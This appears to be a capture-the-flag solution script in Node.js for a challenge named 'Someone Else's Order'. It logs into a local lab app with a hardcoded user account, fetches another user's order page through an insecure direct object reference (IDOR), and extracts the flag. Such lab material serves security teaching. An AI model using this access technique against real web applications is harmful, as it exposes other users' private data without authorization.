#!/usr/bin/env node
// Challenge 4 - Someone Else's Order: IDOR on /orders/:id.
// Usage: node solutions/04-someone-elses-order.js [base_url]
const BASE = process.argv[2] || 'http://localhost:3000';

(async () => {
  const res = await fetch(`${BASE}/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ username: 'alice', password: 'alice2026!', next: '/' }),
    redirect: 'manual',
  });
  if (res.status !== 302) throw new Error(`login failed with HTTP ${res.status}`);
  const cookie = res.headers.get('set-cookie').split(';')[0];

  const page = await (await fetch(`${BASE}/orders/2`, { headers: { Cookie: cookie } })).text();
  const flag = page.match(/CMCTF\{[^}]+\}/);
  if (!flag) throw new Error('flag not found on /orders/2');
  console.log(flag[0]);
})().catch((e) => { console.error(e.message); process.exit(1); });
